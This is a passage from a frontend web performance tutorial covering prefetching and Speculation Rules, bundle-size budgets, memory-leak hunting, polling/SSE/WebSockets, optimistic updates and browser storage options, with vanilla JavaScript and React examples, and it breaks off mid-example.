const viewportObserver = new IntersectionObserver((entries) => {
  for (const entry of entries) {
    if (!entry.isIntersecting) continue;
    viewportObserver.unobserve(entry.target);
    (globalThis.requestIdleCallback ?? setTimeout)(() => prefetchRoute(entry.target.href));
  }
});
document.querySelectorAll('a[data-prefetch="viewport"]').forEach(a => viewportObserver.observe(a));
```

Data prefetching only helps if the next page reads from the **same cache** the prefetch wrote to. With TanStack Query that's `queryClient.prefetchQuery({ queryKey, queryFn })`; with the `QueryCache` from [topic 5](#5-data-caching-deduplication-and-stale-while-revalidate) it's `queryCache.fetch(key, fetcher)`.

### Build it: Speculation Rules for multi-page sites

For classic multi-page sites, **Speculation Rules** are a JSON script that tells the browser which links to prefetch or even fully **prerender** in a hidden tab, so the next page appears instantly:

```html
<script type="speculationrules">
{
  "prefetch": [{
    "source": "document",
    "where": { "and": [ { "href_matches": "/*" }, { "not": { "href_matches": "/logout" } } ] },
    "eagerness": "moderate"
  }]
}
</script>
```

`"eagerness": "moderate"` means roughly "on hover or pointerdown"; `"conservative"` waits for pointerdown; `"eager"` and `"immediate"` speculate earlier. Speculation Rules are **not Baseline**. As of December 2026, Chromium browsers support both `prefetch` and `prerender` (Chrome 109+); Safari added `prefetch` rules, but not `prerender`, in Safari 27.3 (released that month); Firefox has only a partial implementation in Nightly. Browsers without support ignore the script, so it's a safe progressive enhancement ([topic 41](#41-feature-detection-polyfills-and-progressive-enhancement)). Never prerender links with side effects (logout, "add to cart" as a link).

### React version

Frameworks do most of this for you: Next.js prefetches `<Link>` targets in the viewport in production, and React Router's `<Link prefetch="intent">` prefetches on hover and focus (framework mode). With TanStack Query, a hand-rolled intent prefetch is a few lines:

```tsx
import { useQueryClient } from '@tanstack/react-query';
import { Link } from 'react-router';

type Product = { id: string; name: string };
declare function fetchProduct(id: string): Promise<Product>;

function ProductLink({ product }: { product: Product }) {
  const queryClient = useQueryClient();
  const prefetch = () =>
    queryClient.prefetchQuery({
      queryKey: ['product', product.id],
      queryFn: () => fetchProduct(product.id),
      staleTime: 30_000,                 // don't refetch if we prefetched it recently
    });
  return (
    <Link to={`/products/${product.id}`} onPointerEnter={prefetch} onFocus={prefetch} onPointerDown={prefetch}>
      {product.name}
    </Link>
  );
}
```

React 19 also exposes resource-hint functions from `react-dom` (`prefetchDNS`, `preconnect`, `preload`, `preinit`) that you can call from components; see [06-react-guide.md §4.7](./06-react-guide.md#47-react-19-dom-features).

### Pitfalls

- **Prefetching everything.** Every link on a page full of links means megabytes of wasted data on a phone plan and competition with what the user is loading *now*. Prefetch on intent, and limit viewport prefetching to a few likely targets.
- **Prefetching personalized or rapidly changing data** that will be stale by the time the user clicks. Set a `staleTime` that matches how long the data stays valid.
- **Prefetching responses with side effects.** Only prefetch safe `GET` requests. A "link" that changes state on `GET` is already a bug ([topic 42](#42-frontend-security-essentials)).
- **Prefetched code that never gets used** still costs execution time if you `import()` it eagerly, because `import()` runs the module's top-level code. To download without executing, use `<link rel="prefetch">` (low priority, for a likely next navigation) or `<link rel="modulepreload">` (high priority, for a module this page will need soon; it is fetched and compiled but not run).
- **Ignoring data-saver and slow connections.** Check `navigator.connection?.saveData` and `effectiveType` where available (Chromium only), and skip speculative work.
- **Analytics confusion.** Prerendered pages that are never shown can count as page views if your analytics doesn't check `document.prerendering`.

### When not to use it

- **Low-probability targets.** If only 2% of users click a link, prefetching it for everyone wastes 98% of the bandwidth.
- **Very large resources** (videos, big PDFs, huge data exports).
- **When the real problem is that the next page is slow.** Prefetching hides a 4-second API only for users whose intent you guessed. Fix the slow endpoint first.

### Practice

1. Add hover, focus and pointerdown prefetching for route chunks in a small app. In the Network tab, confirm each chunk is downloaded once and before the click.
2. Measure the click-to-content time for a product page with and without data prefetching, on "Slow 4G".
3. Add a Speculation Rules script to a static multi-page site, then verify in Chrome DevTools → Application → Speculative loads which pages were prefetched.

Stuck? See the [hints and solutions for this topic](#s22-prefetching-on-intent-and-perceived-speed).

---

## 23. Bundle size: tree shaking and performance budgets

### The problem

JavaScript is the most expensive resource on the web, byte for byte. An image of 300 KB only needs decoding; 300 KB of JavaScript must be downloaded, **parsed, compiled and executed** on the main thread, and on a mid-range phone that can take seconds. Bundles grow quietly: someone imports a whole utility library for one function, a date library brings every locale, a chart library lands in the main bundle because one page uses it.

Nobody decides to ship 2 MB of JavaScript. It happens one reasonable-looking `import` at a time, unless you **measure** and **set limits**.

### How it works

Three mechanisms keep bundles small:

1. **Tree shaking**: the bundler (Vite/Rollup, webpack, esbuild) follows `import`/`export` statements and drops exports nobody uses. It only works with **static ES module syntax**, because only then can the bundler know at build time what is used.
2. **Code splitting**: moving code that isn't needed for the first screen into separate chunks loaded later ([topic 15](#15-lazy-loading-and-code-splitting)).
3. **Budgets**: a number ("main bundle ≤ 170 KB compressed") checked automatically in CI, so growth is noticed in the pull request that causes it, not six months later.

**What stops tree shaking:**
- **CommonJS** (`require`, `module.exports`): dynamic by nature, so bundlers usually include the whole module.
- **Side effects at import time**: a module that patches globals or registers itself when imported can't be dropped safely. Packages declare `"sideEffects": false` in `package.json` to tell the bundler their modules are safe to drop.
- **Namespace-style usage that defeats analysis**, such as `import * as _ from 'lodash'` from a CommonJS build, or computed property access like `utils[name]()`.
- **Barrel files** (`index.js` re-exporting everything) can make bundlers and dev servers process far more code than you use, especially when any re-exported module has side effects.

### Build it: find what's in your bundle

```bash
# Vite: build, then open an interactive treemap of every module in every chunk
npm install --save-dev rollup-plugin-visualizer
```

```js
// vite.config.js
import { defineConfig } from 'vite';
import { visualizer } from 'rollup-plugin-visualizer';

export default defineConfig({
  plugins: [visualizer({ filename: 'dist/stats.html', gzipSize: true, brotliSize: true })],
});
```

Read the treemap like a detective:
- **Big boxes you don't recognize** are usually dependencies of dependencies.
- **The same library twice** (two versions of `lodash`, or both `moment` and `date-fns`) means duplicate dependencies; `npm ls <package>` shows who pulls them in.
- **Locale or icon folders** imported wholesale (all 700 icons for the 12 you use).
- **Server-only or dev-only code** that leaked into the client bundle.

Before adding a dependency, check its cost on a site like Bundlephobia or pkg-size, and ask whether the platform already does it (`Intl` for formatting, `structuredClone` for deep copies, `fetch` instead of an HTTP library).

### Build it: tree-shakeable imports

```js
// ❌ CommonJS lodash: pulls in the whole library (~70 KB minified)
import _ from 'lodash';
_.debounce(fn, 300);

// ✅ ES module build with named imports: only debounce and its helpers
import { debounce } from 'lodash-es';

// ✅ Or: no dependency at all. You built debounce in topic 1.
```

```js
// ❌ Every icon in the bundle
import * as Icons from './icons/index.js';
const Icon = Icons[name];

// ✅ Static imports of what you use, or a dynamic import per icon
import { SearchIcon, CloseIcon } from './icons/index.js';
const loadIcon = (name) => import(`./icons/${name}.js`);   // bundlers create one chunk per file
```

### Build it: a performance budget in CI

A budget is only useful if it **fails the build**. A dependency-free check you can run after `vite build`:

```js
// scripts/check-budget.mjs: fail CI when compressed JS exceeds the budget
import { readdirSync, readFileSync } from 'node:fs';
import { join } from 'node:path';
import { gzipSync } from 'node:zlib';

const BUDGET_KB = { 'index': 170, 'total': 500 };      // gzip sizes, in KB
const dir = 'dist/assets';
let total = 0, failed = false;

for (const file of readdirSync(dir).filter(f => f.endsWith('.js'))) {
  const kb = gzipSync(readFileSync(join(dir, file))).length / 1024;
  total += kb;
  const name = file.split('-')[0];                     // "index-3f9a2c.js" → "index"
  if (BUDGET_KB[name] && kb > BUDGET_KB[name]) {
    console.error(`✗ ${file}: ${kb.toFixed(1)} KB > budget ${BUDGET_KB[name]} KB`);
    failed = true;
  }
}
console.log(`Total JS: ${total.toFixed(1)} KB (budget ${BUDGET_KB.total} KB)`);
if (total > BUDGET_KB.total) failed = true;
process.exit(failed ? 1 : 0);
```

Tools such as `size-limit` do the same with nicer reports and can measure execution time too. Lighthouse CI can enforce budgets on real metrics (LCP, total blocking time) as well as bytes.

**What should the budget be?** Work backwards from a target: "interactive within 3–5 seconds on a mid-range phone on a 4G connection" leaves room for only a few hundred KB of compressed JavaScript in total for the critical path. Start with your current size, forbid growth, then ratchet it down.

### React version

React-specific bundle wins:
- **Split by route** with `lazy` ([topic 15](#15-lazy-loading-and-code-splitting)); this is usually the biggest single improvement.
- **Server Components** (in frameworks such as Next.js) keep components that only render static content out of the client bundle entirely; their code never ships ([06-react-guide.md §4.8](./06-react-guide.md#48-react-server-components-and-server-functions)).
- **Watch heavy component libraries.** Importing one component from a UI kit can pull in its theme system, icon set and animation library. Check the treemap after adding one.
- **Production builds only.** React's development build is several times larger and slower. Measure only production builds.

### Pitfalls

- **Measuring uncompressed sizes.** Users download compressed (gzip or Brotli) files; budgets should use compressed size. But remember **parse and execution cost depends on the uncompressed size**.
- **Optimizing bytes, ignoring execution.** A small bundle that runs 800 ms of initialization code on load is still slow. Check the Performance panel for "Evaluate Script".
- **Polyfilling for browsers you don't support.** A broad `browserslist` target pulls in polyfills and transpiled code for every user ([topic 41](#41-feature-detection-polyfills-and-progressive-enhancement)).
- **Budgets without enforcement.** A number in a wiki page is a wish. Put it in CI.
- **`"sideEffects": false` on a package that has side effects** (CSS imports, polyfills) silently deletes needed code in production. Mark those files explicitly: `"sideEffects": ["*.css", "./src/polyfills.js"]`.

### When not to use it

- **Micro-optimizing a small internal tool** used on fast office machines. A budget still helps; heroic byte-shaving doesn't.
- **Replacing a well-tested library with a hand-rolled one** just to save 5 KB, when the library handles edge cases you'd miss (date math, sanitization, accessibility).
- **Splitting so aggressively** that every interaction waits for a network request.

### Practice

1. Add `rollup-plugin-visualizer` to a project, find the three largest dependencies, and remove or replace at least one.
2. Write the budget script for your project, set the budget at the current size, and make CI fail when it grows.
3. Find a CommonJS import in a project, switch it to an ES module alternative (or the platform), and measure the difference in the treemap.

Stuck? See the [hints and solutions for this topic](#s23-bundle-size-tree-shaking-and-performance-budgets).

---

## 24. Memory leaks: finding and fixing them

### The problem

JavaScript has a garbage collector, so how can it leak memory? Easily: the garbage collector only frees objects that are **unreachable**. If anything still points at an object (a listener, a timer, a cache, a closure, a global), it stays in memory forever, along with everything *it* points at.

Memory leaks barely matter on a page that's reloaded every minute. They matter enormously in **single-page apps** that stay open all day: dashboards, email clients, chat apps, editors. Each navigation leaks a little, and after a few hours the tab uses 2 GB, everything slows down, and eventually the browser kills it. Leaks also cause **behavior bugs**: a handler on an unmounted component that still fires, a timer that updates a page you left.

### How it works

The garbage collector starts from **roots** (the global object, the current call stack, active timers and listeners) and marks everything reachable from them. Everything else is freed. A leak is an unintended path from a root to memory you no longer need (see [04-javascript-modern-syntax.md T2.20](./04-javascript-modern-syntax.md#t220-memory-management-and-garbage-collection) for the basics).

The usual suspects, in rough order of how often they bite:

| Leak | What keeps the memory alive | Fix |
|---|---|---|
| **Event listeners** on `window`, `document` or long-lived elements | The listener closure, and everything it references (often a whole component) | Remove on cleanup; use `{ signal }` with an `AbortController`; `{ once: true }` |
| **Timers** (`setInterval`, recursive `setTimeout`) | The callback closure; the timer is a root until cleared | `clearInterval`/`clearTimeout` on cleanup |
| **Subscriptions** (emitters, stores, WebSockets, observers) | The subscriber function | Call the unsubscribe function / `disconnect()` |
| **Detached DOM nodes** | A JS reference (array, Map, variable) to elements already removed from the page | Drop the references; key caches with `WeakMap` |
| **Unbounded caches and arrays** | The cache itself (a module-level `Map` that only grows) | LRU limits ([topic 3](#3-memoization-and-lru-caches)), `WeakMap`, expiry |
| **Closures holding big data** | A small long-lived function that closes over a huge array | Don't capture what you don't need; null out references |
| **Forgotten globals** | `window.something = bigObject`, or an accidental global in sloppy mode | Modules and strict mode; avoid globals |
| **Console logs in production** | DevTools keeps logged objects alive while open | Strip debug logs from production builds |

### Build it: leak-proof setup and teardown

The structural fix is to **pair every setup with a teardown**, and to make teardown a single call. An `AbortController` per component or widget does exactly that ([topic 4](#4-race-conditions-and-request-cancelation)):

```js
function mountSearchWidget(root) {
  const controller = new AbortController();
  const { signal } = controller;

  // Listeners: all removed when the signal aborts
  window.addEventListener('resize', onResize, { signal });
  root.addEventListener('input', onInput, { signal });

  // Timers: clear them on abort
  const refreshId = setInterval(refresh, 30_000);
  signal.addEventListener('abort', () => clearInterval(refreshId));

  // Observers and subscriptions: disconnect on abort
  const observer = new ResizeObserver(onResize);
  observer.observe(root);
  signal.addEventListener('abort', () => observer.disconnect());

  const unsubscribe = store.subscribe(render);
  signal.addEventListener('abort', unsubscribe);

  // In-flight requests: canceled on abort
  fetch('/api/suggestions', { signal }).then(r => r.json()).then(render).catch(() => {});

  function onResize() { /* … */ }
  function onInput() { /* … */ }
  function refresh() { /* … */ }
  function render() { /* … */ }

  return () => controller.abort();          // ONE call tears everything down
}

const unmount = mountSearchWidget(document.querySelector('#search'));
// later, on navigation:
unmount();
```

JavaScript's `using` declarations and `DisposableStack` (ES2026, see [04-javascript-modern-syntax.md T3.18](./04-javascript-modern-syntax.md#t318-explicit-resource-management-using-and-await-using--new)) formalize the same idea for scoped resources.

### Build it: detached DOM nodes and `WeakMap`

```js
// ❌ LEAK: this Map holds every row element ever rendered, even after the list is cleared
const rowData = new Map();
function renderRow(item) {
  const el = document.createElement('li');
  rowData.set(el, item);          // strong reference from a long-lived Map
  return el;
}
list.replaceChildren();           // rows are gone from the page, but not from memory

// ✅ FIX: a WeakMap doesn't keep its keys alive
const rowDataFixed = new WeakMap();
```

A **detached** node is one that's no longer in the document but still referenced from JavaScript. One detached `<li>` is tiny, but a detached node keeps its **entire subtree and its parent chain** alive, so a single reference to a removed table cell can keep the whole old table in memory.

### How to find leaks in DevTools

The method is always the same: **do something, undo it, and check whether memory came back.**

1. Open DevTools → **Memory**. Choose **Heap snapshot**.
2. Load the page and take **snapshot 1** (click the trash-can "Collect garbage" icon first).
3. Perform the suspected action several times: open and close the modal 10 times, navigate to a page and back 10 times. Repeating it makes the leak big enough to stand out.
4. Collect garbage, take **snapshot 2**.
5. In snapshot 2, switch the view to **Comparison** (against snapshot 1) and sort by **# Delta** or **Size Delta**. Things that grew by 10 when you repeated the action 10 times are your leak.
6. Type **"Detached"** in the class filter to find detached DOM trees.
7. Click an object and read the **Retainers** panel at the bottom: it shows the chain of references keeping it alive, ending at the root. The interesting line is usually your own code (a closure name, a `Map`, an event listener).

Other tools:
- **Performance monitor** (Command menu → "Show Performance monitor"): live graphs of JS heap size, DOM node count and event listeners. A staircase pattern that never comes down during repeated actions means a leak.
- **Allocation instrumentation on timeline** (Memory panel): records *when* objects were allocated, with blue bars for memory still alive at the end.
- **`getEventListeners(element)`** in the Chrome console lists listeners on an element.
- **`performance.memory`** is non-standard and Chromium-only; the standardized `performance.measureUserAgentSpecificMemory()` works only in cross-origin-isolated pages. For field data, track memory trends through RUM sampling ([topic 31](#31-observability-error-tracking-rum-and-source-maps)) rather than relying on either.

### React version

In React, every effect that sets something up must return a cleanup function. That's the whole rule, and StrictMode runs setup → cleanup → setup in development precisely to catch effects that break it:

```tsx
import { useEffect, useState } from 'react';

function useWindowWidth() {
  const [width, setWidth] = useState(() => window.innerWidth);
  useEffect(() => {
    const controller = new AbortController();
    window.addEventListener('resize', () => setWidth(window.innerWidth), { signal: controller.signal });
    const id = setInterval(() => setWidth(window.innerWidth), 5000);   // belt and braces, for the example
    return () => { controller.abort(); clearInterval(id); };           // no leak on unmount
  }, []);
  return width;
}
```

React-specific leak sources:
- **Closures in long-lived places**: passing a callback that closes over large props to a module-level emitter or store and never unsubscribing.
- **Refs to DOM nodes** stored outside React (in a module-level array) after the component unmounts.
- **Third-party widgets** (maps, charts, editors) that need an explicit `destroy()` call in cleanup.
- **`<Activity mode="hidden">`** keeps state and DOM alive on purpose (effects are cleaned up). Hidden screens still use memory, so don't keep dozens of them.

### Pitfalls

- **Taking snapshots without forcing garbage collection.** Uncollected garbage looks like a leak. Click "Collect garbage" first (heap snapshots also collect automatically, but be explicit).
- **Investigating with DevTools console logs present.** Objects you `console.log` are retained by the console. Clear the console, or remove logs, before measuring.
- **Measuring once.** Memory naturally rises after the first use (caches warm up, code compiles). Repeat the action many times and look for steady growth.
- **Blaming the framework.** It's almost always a listener, timer, subscription or cache in application code.
- **Assuming `WeakMap` solves every cache leak.** It only helps when the *key* is an object whose lifetime you want to follow. String-keyed caches need a size limit or expiry.

### When not to use it

You can't "not use" leak prevention, but you can avoid wasted effort:
- **Don't hunt leaks you can't measure.** If memory returns to baseline after repeated actions, there's no leak, however suspicious the code looks.
- **Short-lived multi-page sites** reclaim everything on navigation; focus leak work on long-lived SPAs and embedded widgets.
- **Don't use `WeakRef`/`FinalizationRegistry` as a leak fix.** Garbage collection timing is unpredictable; use them only for advanced caches.

### Practice

1. Build a page with a "Open widget / Close widget" button where the widget adds a `resize` listener and an interval and never removes them. Find the leak with heap snapshots (Comparison view) and the Performance monitor, then fix it with an `AbortController`.
2. Create a detached DOM tree leak with a module-level array of removed elements. Find it with the "Detached" filter and follow its retainers to your array.
3. Audit one of your React projects: list every `useEffect` that subscribes, listens or starts a timer, and confirm each has a cleanup. Turn on StrictMode if it's off and fix what breaks.

Stuck? See the [hints and solutions for this topic](#s24-memory-leaks-finding-and-fixing-them).

---

## 25. Real-time data: polling, SSE and WebSockets

### The problem

Notifications, chat, live scores, stock prices, collaborative editing: the server has new data, and the page should show it **without the user refreshing**. HTTP is request/response, so the server can't simply push to the browser. There are four ways around that.

### How it works: the four approaches

```text
Short polling:  client: "anything new?" → "no"   (every 5 s, forever)
Long polling:   client: "anything new?" → server waits... → "yes, here" → client asks again immediately
SSE:            one long-lived HTTP response; the server keeps writing events into it
WebSocket:      a persistent two-way connection; both sides send messages any time
```

| | Short polling | Long polling | Server-Sent Events (SSE) | WebSocket |
|---|---|---|---|---|
| Direction | Client asks | Client asks | Server → client | Both ways |
| Latency | Up to the interval | Low | Low | Lowest |
| Server cost | Many wasted requests | Held connections | One connection per client | One connection per client |
| Auto-reconnect | n/a | Manual | ✅ Built in | ❌ Manual |
| Works through proxies and firewalls | ✅ | ✅ | ✅ Plain HTTP | Usually |
| Good for | Rare updates, simplicity | Legacy systems | Notifications, feeds, live dashboards, streaming AI responses | Chat, games, collaborative editing |

### Build it: short polling that pauses and backs off

```js
function createPoller(fn, { interval = 5000, maxInterval = 60_000 } = {}) {
  let timer = null;
  let delay = interval;
  let stopped = false;
  let running = false;                                 // is a poll in flight right now?

  async function tick() {
    timer = null;
    if (stopped || running || document.visibilityState === 'hidden') return;   // paused; resumes on visibilitychange
    running = true;
    try {
      await fn();
      delay = interval;                                // success: back to the normal rhythm
    } catch (err) {
      delay = Math.min(maxInterval, delay * 2);        // failing: slow down (backoff idea from topic 6)
      console.warn('poll failed, next try in', delay, 'ms', err);
    } finally {
      running = false;
    }
    if (!stopped) timer = setTimeout(tick, delay);     // next poll AFTER this one finishes
  }

  function onVisibility() {
    // Refresh right away when the user comes back, unless a poll is already scheduled or in flight
    // (a quick hide-and-show during a slow request must not start a second, overlapping poll).
    if (document.visibilityState === 'visible' && timer === null && !running && !stopped) tick();
  }
  document.addEventListener('visibilitychange', onVisibility);

  tick();
  return () => { stopped = true; clearTimeout(timer); document.removeEventListener('visibilitychange', onVisibility); };
}

const stopPolling = createPoller(async () => {
  const res = await fetch('/api/notifications');
  if (!res.ok) throw new Error(`HTTP ${res.status}`);
  renderNotifications(await res.json());
});
```

Use `setTimeout` chaining, not `setInterval`: with `setInterval`, slow responses pile up and overlap. Pausing while the tab is hidden saves battery and server load, and polling immediately when it becomes visible again means the user never sees stale data after switching back.

### Build it: Server-Sent Events

```js
const events = new EventSource('/api/stream');

events.onmessage = (event) => {
  const update = JSON.parse(event.data);
  renderUpdate(update);
};

events.addEventListener('price', (event) => updatePrice(JSON.parse(event.data))); // named events

events.onerror = () => {
  // the browser reconnects automatically; show a "reconnecting" state if you like
};
```

The server responds with `Content-Type: text/event-stream` and writes lines like `data: {...}\n\n`. On reconnect, the browser sends the last event ID it saw (`Last-Event-ID`), so the server can replay what was missed.

### Build it: WebSockets with reconnection

```js
function connect(url, onMessage) {
  let socket;
  let attempt = 0;
  let closedByUser = false;
  let reconnectTimer = null;

  function open() {
    reconnectTimer = null;
    if (closedByUser) return;
    socket = new WebSocket(url);
    socket.onopen = () => { attempt = 0; };
    socket.onmessage = (event) => onMessage(JSON.parse(event.data));
    socket.onclose = () => {
      if (closedByUser) return;
      const delay = Math.min(30_000, 1000 * 2 ** attempt++) * Math.random(); // backoff + jitter (topic 6)
      reconnectTimer = setTimeout(open, delay);
    };
  }

  open();
  return {
    // Returns false when the message could not be sent (not connected): the caller decides whether to queue it.
    send: (data) => socket.readyState === WebSocket.OPEN ? (socket.send(JSON.stringify(data)), true) : false,
    close: () => {
      closedByUser = true;
      clearTimeout(reconnectTimer);   // a reconnect may be waiting: without this, close() during backoff reconnects anyway
      socket.close();
    },
  };
}
```

The `reconnectTimer` detail is easy to miss and causes a classic leak: the user leaves the page while the socket is down and waiting to reconnect, `close()` runs, and a few seconds later the forgotten timer opens a brand-new connection that nothing will ever close.

Production WebSocket clients also need **heartbeats** (ping/pong messages to detect dead connections), **message queuing** while disconnected, and **resubscribing** to channels after reconnecting.

### React version

A real-time connection is an **external system**, so it lives in an effect with a cleanup that closes it. Put the connection in one place (a hook or a store), not in every component that shows the data:

```tsx
import { useEffect, useState } from 'react';

type Price = { symbol: string; price: number };

export function useLivePrice(symbol: string) {
  const [price, setPrice] = useState<number | null>(null);
  useEffect(() => {
    const events = new EventSource(`/api/prices?symbol=${encodeURIComponent(symbol)}`);
    events.addEventListener('price', (e) => setPrice((JSON.parse(e.data) as Price).price));
    return () => events.close();     // symbol changed or unmounted: close the stream
  }, [symbol]);
  return price;
}
```

For many components reading the same stream, keep one connection in a store and read it with `useSyncExternalStore` ([topic 5](#5-data-caching-deduplication-and-stale-while-revalidate) shows the pattern). A handler that needs the latest props without reconnecting is what `useEffectEvent` is for ([06-react-guide.md §4.11](./06-react-guide.md#411-newest-additions-react-191-192-and-193)).

### Pitfalls

- **Choosing WebSockets by default.** If data only flows server → client, SSE is simpler and reconnects by itself.
- **Missing updates during disconnects.** After reconnecting, fetch what changed since the last known event or version.
- **Never closing connections** when a component unmounts or the user logs out.
- **The HTTP/1.1 connection limit.** Browsers allow only about 6 connections per origin over HTTP/1.1, and each open `EventSource` uses one for its whole life. Six tabs with an SSE stream each, and a seventh tab can't load anything from that origin. Serve SSE over HTTP/2 or HTTP/3 (which multiplex many streams over one connection), or share one connection across tabs ([topic 27](#27-browser-storage-and-cross-tab-sync) shows `BroadcastChannel`).
- **Proxies that buffer or time out idle connections.** Send a comment line (`: ping`) every 15–30 seconds to keep SSE streams alive, and heartbeats for WebSockets.
- **Thundering herd.** When a server restarts, every client reconnects at the same instant. Jitter spreads them out.
- **Authentication.** `EventSource` and the browser `WebSocket` constructor can't set request headers, so there is no `Authorization: Bearer …`. Use a cookie session (`new EventSource(url, { withCredentials: true })` for cross-origin), or a short-lived, single-use ticket fetched just before connecting. Don't put a long-lived token in the URL: URLs end up in server logs. If you need headers on a server-to-client stream, read a streaming `fetch` response instead of using `EventSource`.

### When not to use it

- **Data that changes rarely or that users don't watch.** Refetch on focus or on navigation; it's simpler and cheaper than any push channel.
- **WebSockets for one-way updates.** SSE or polling are simpler, work with ordinary HTTP infrastructure, and reconnect by themselves.
- **Real-time for its own sake.** Ask whether users benefit from seeing a change within one second rather than within one minute.

### Practice

1. Build a notification badge with `createPoller` and verify in the Network tab that polling stops while the tab is hidden and resumes immediately when you return.
2. Write a tiny Node server that streams the time every second over SSE, and display it.
3. Build the reconnecting WebSocket client and test it by stopping and restarting the server.

Stuck? See the [hints and solutions for this topic](#s25-real-time-data-polling-sse-and-websockets).

---

## 26. Optimistic updates

### The problem

The user clicks "Like". The request takes 600 ms. If the heart only turns red after the server responds, the app feels sluggish, especially on mobile.

**Optimistic update:** *update the UI immediately as if the request succeeded, then roll back if it fails.*

### How it works

1. Save the current state (for rollback).
2. Apply the change to the UI immediately.
3. Send the request.
4. On success: optionally replace the optimistic data with the server's version (it may include IDs, timestamps).
5. On failure: **restore the saved state** and tell the user.

### Build it

```js
async function toggleLike(post) {
  const previous = { liked: post.liked, likes: post.likes };   // 1. snapshot

  post.liked = !post.liked;                                     // 2. apply immediately
  post.likes += post.liked ? 1 : -1;
  render(post);

  try {
    const res = await fetch(`/api/posts/${post.id}/like`, {     // 3. send
      method: post.liked ? 'PUT' : 'DELETE',
    });
    if (!res.ok) throw new Error(`HTTP ${res.status}`);
  } catch {
    Object.assign(post, previous);                              // 5. roll back
    render(post);
    showToast("Couldn't update like. Please try again.");
  }
}
```

### React version

React 19's `useOptimistic` shows a temporary state while an Action is pending, and automatically falls back to the real state when it finishes:

```tsx
import { useOptimistic, startTransition } from 'react';

type Post = { id: string; liked: boolean; likes: number };
declare function showToast(message: string): void;

function LikeButton({ post, onToggle }: { post: Post; onToggle: (id: string) => Promise<void> }) {
  const [optimistic, setOptimistic] = useOptimistic(
    post,
    (current: Post) => ({ ...current, liked: !current.liked, likes: current.likes + (current.liked ? -1 : 1) }),
  );

  function handleClick() {
    startTransition(async () => {
      setOptimistic(post);         // show the change immediately
      try {
        await onToggle(post.id);   // when the Action ends, React shows the real `post` again
      } catch {
        showToast("Couldn't update like. Please try again.");   // the revert is automatic; the explanation isn't
      }
    });
  }

  return (
    <button onClick={handleClick} aria-pressed={optimistic.liked}>
      {optimistic.liked ? '♥' : '♡'} {optimistic.likes}
    </button>
  );
}
```

The real state comes from the parent: on success, the parent's data updates; on failure, it doesn't, so the button reverts automatically. Catch the failure inside the Action, as above, so you can tell the user why the heart went back. If you let the error escape, the standalone `startTransition` only reports it globally (through `reportError`, which reaches `window`'s `error` event), and the user sees a silent revert. TanStack Query offers the same pattern through mutation `onMutate` and `onError` callbacks.

### Pitfalls

- **Rapid repeated clicks.** Like, unlike, like, with responses arriving out of order, leaves a wrong final state. Disable the button while pending, or always send the *desired final state* rather than "toggle".
- **Silent rollback.** If the UI quietly reverts, users think the app is broken. Always explain.
- **Optimistic IDs.** A newly created item needs a temporary ID (e.g. `crypto.randomUUID()`) that you swap for the server's ID on success.
- **Rolling back over newer changes.** Restoring a whole saved snapshot after a failure also wipes out anything that changed while the request was in flight (a second optimistic edit, a real-time update). Roll back only the fields this request changed, or refetch the item from the server after a failure.

### When not to use it

Optimism is a bet that the request will succeed. Take it when failure is rare and cheap to undo; don't when being wrong costs the user something.

| ✅ Good for | ❌ Avoid for |
|---|---|
| Likes, stars, bookmarks | Payments, purchases |
| Reordering lists, toggling checkboxes | Deleting important data (use undo instead, [topic 33](#33-undo-and-redo)) |
| Sending chat messages (show as "sending…") | Anything whose failure is likely or costly, or that the server may reject for reasons the client can't know (permissions, stock, validation) |

### Practice

1. Build a todo list where adding, toggling and deleting are optimistic, with a fake API that fails 30% of the time.
2. Show unsent chat messages greyed out with a "Retry" button when sending fails.
3. Break it on purpose with rapid clicking and fix the ordering problem.

Stuck? See the [hints and solutions for this topic](#s26-optimistic-updates).

---

## 27. Browser storage and cross-tab sync

### The problem

"Where should I store this?" comes up in every app: a theme preference, a draft message, a cached product list, an auth session, 50 MB of offline data, the user's recently viewed items. The browser offers six or seven storage mechanisms with very different sizes, speeds, lifetimes, security properties and APIs. Picking the wrong one causes real bugs: a frozen UI from writing megabytes to `localStorage`, a session token stolen through XSS, data that silently vanishes on iOS, tabs that disagree about who is logged in.

### How it works: the options compared

| Storage | Capacity (per origin) | API | Lifetime | Sent to server? | Readable by JS? | Best for |
|---|---|---|---|---|---|---|
| **Cookies** | ~4 KB each, small total | `document.cookie` (awkward), `Set-Cookie` header, Cookie Store API | Until expiry or session end | ✅ With every request to that domain | ❌ Not if `HttpOnly` | Sessions/auth (as `HttpOnly; Secure; SameSite`) |
| **`localStorage`** | 5 MiB | Synchronous, strings only | Until cleared | ❌ | ✅ | Small preferences (theme, dismissed banners) |
| **`sessionStorage`** | 5 MiB | Synchronous, strings only | Per tab; survives reload, not closing the tab | ❌ | ✅ | Per-tab state (a wizard's progress, a scroll position) |
| **IndexedDB** | Large (a share of disk, see below) | Asynchronous, structured data, indexes, transactions | Until cleared or evicted | ❌ | ✅ | App data, offline data, queues, large caches |
| **Cache API** | Same quota as IndexedDB | Asynchronous, `Request` → `Response` pairs | Until cleared or evicted | ❌ | ✅ | HTTP responses, usually from a service worker ([topic 28](#28-offline-support-service-workers-and-indexeddb)) |
| **OPFS** (Origin Private File System) | Same quota | Async, plus fast sync access in workers | Until cleared or evicted | ❌ | ✅ | Large files, SQLite-in-the-browser, editors |
| **Memory** (JS variables, a store) | RAM | Synchronous | Until reload | ❌ | ✅ | Everything that doesn't need to survive a reload |

**Quotas and eviction (from MDN, December 2026):**
- Web Storage: **5 MiB for `localStorage` and 5 MiB for `sessionStorage`** per origin. Going over throws a `QuotaExceededError`.
- IndexedDB, Cache API and OPFS share one quota: Chrome allows up to about **60% of total disk** per origin; Firefox allows the smaller of **10% of disk or 10 GiB** for "best-effort" storage (up to 50% when persistent); Safari (macOS 14/iOS 17 and later) allows about **60% of disk** per origin for browser apps, less in embedded web views.
- Under storage pressure, browsers **evict whole origins**, least recently used first. `navigator.storage.persist()` asks to be exempt.
- Safari additionally **deletes script-written storage for sites the user hasn't interacted with in seven days of browser use** (when tracking prevention is on). For a web app used weekly or less, assume local data can disappear and keep the server as the source of truth.

```js
// How much am I using, and can I protect it from eviction?
const { usage, quota } = await navigator.storage.estimate();
console.log(`Using ${(usage / 1e6).toFixed(1)} MB of ~${(quota / 1e6).toFixed(0)} MB`);
const persisted = await navigator.storage.persist();   // Firefox may prompt; others decide automatically
```

### Build it: a safe `localStorage` wrapper

`localStorage` throws in surprising places (quota exceeded, storage disabled by policy, some private-browsing modes), returns `null` for missing keys, and stores only strings. Wrap it once:

```js
function createStore(namespace, { version = 1 } = {}) {
